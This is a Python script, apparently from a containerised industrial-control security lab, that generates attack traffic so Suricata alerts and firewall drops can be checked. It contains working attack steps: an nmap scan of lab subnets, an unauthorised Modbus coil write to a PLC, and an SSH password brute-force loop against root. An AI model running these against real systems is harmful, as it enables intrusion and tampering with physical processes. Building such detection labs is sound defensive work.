#!/usr/bin/env python3
"""Generate lab attack traffic so Suricata and firewall logs can be inspected."""

from __future__ import annotations

import subprocess
import sys
import time
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
LOGS = ROOT / "logs"


def run(cmd: list[str], timeout: float = 40.0) -> subprocess.CompletedProcess[str]:
    print("+", " ".join(cmd), flush=True)
    return subprocess.run(cmd, cwd=ROOT, text=True, capture_output=True, timeout=timeout, check=False)


def compose_exec(service: str, command: list[str], timeout: float = 40.0) -> subprocess.CompletedProcess[str]:
    return run(["docker", "compose", "exec", "-T", service, *command], timeout=timeout)


def show_tail(path: Path, lines: int = 12) -> None:
    print(f"\n== {path.relative_to(ROOT)} ==")
    if not path.exists():
        print("(no file yet)")
        return
    content = path.read_text(encoding="utf-8", errors="replace").splitlines()
    if not content:
        print("(empty)")
        return
    for line in content[-lines:]:
        print(line)


def wait_for_log_signal(path: Path, needles: list[str], timeout: float = 20.0) -> bool:
    deadline = time.time() + timeout
    while time.time() < deadline:
        if path.exists():
            text = path.read_text(encoding="utf-8", errors="replace")
            if any(needle in text for needle in needles):
                return True
        time.sleep(1)
    return False


def main() -> int:
    ps = run(["docker", "compose", "ps", "--status", "running", "--format", "{{.Name}}"])
    running = set(ps.stdout.split())
    needed = {"attacker", "corp-ws", "hmi", "fw-core", "suricata"}
    if not needed.issubset(running):
        print("lab is not fully running; execute `make up` first", file=sys.stderr)
        return 1

    print("\n[1/4] external reconnaissance against DMZ, corp, OT, and mgmt")
    scan = compose_exec(
        "attacker",
        ["nmap", "-Pn", "-T4", "--max-retries", "1", "-p", "22,80,443,502,514", "10.0.20.10", "10.0.30.10", "10.0.40.10", "10.0.50.20"],
        timeout=60,
    )
    print(scan.stdout or scan.stderr)

    print("\n[2/4] corporate workstation attempts direct Modbus write to the PLC")
    modbus = compose_exec(
        "corp-ws",
        [
            "python3",
            "-c",
            (
                "from pymodbus.client import ModbusTcpClient\n"
                "c=ModbusTcpClient('10.0.40.10', port=502, timeout=2)\n"
                "print('connected' if c.connect() else 'blocked')\n"
                "try:\n"
                "    r=c.write_coil(1, True, slave=1)\n"
                "    print(r)\n"
                "except Exception as e:\n"
                "    print(type(e).__name__, e)\n"
                "c.close()\n"
            ),
        ],
        timeout=15,
    )
    print((modbus.stdout or modbus.stderr).strip())

    print("\n[3/4] SSH brute-force against the DMZ jump host from corporate IT")
    brute = compose_exec(
        "corp-ws",
        [
            "bash",
            "-lc",
            (
                "for i in 1 2 3 4 5 6 7 8; do "
                "ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null "
                "-o PreferredAuthentications=password -o PubkeyAuthentication=no "
                "-o ConnectTimeout=2 -o NumberOfPasswordPrompts=1 "
                "root@10.0.20.10 true >/dev/null 2>&1 || true; "
                "done; echo ssh-brute-done"
            ),
        ],
        timeout=40,
    )
    print((brute.stdout or brute.stderr).strip())

    print("\n[4/4] wait for IDS / firewall log flush")
    drops = LOGS / "firewall-drops.log"
    fast = LOGS / "suricata-fast.log"
    drops_ok = wait_for_log_signal(drops, ["NFT-DROP", "NFT-READY"], timeout=15)
    fast_ok = wait_for_log_signal(
        fast,
        ["OT-LAB", "Unauthorized Modbus", "port scan", "SSH brute"],
        timeout=20,
    )
    if not drops_ok:
        print("warning: firewall-drops.log has no drop/ready markers yet", file=sys.stderr)
    if not fast_ok:
        print("warning: suricata-fast.log has no OT-LAB alerts yet", file=sys.stderr)

    show_tail(fast)
    show_tail(drops)
    show_tail(LOGS / "syslog.log")
    print("\nAttack simulation complete. Inspect ./logs for full output.")
    return 0 if drops_ok else 1


if __name__ == "__main__":
    raise SystemExit(main())
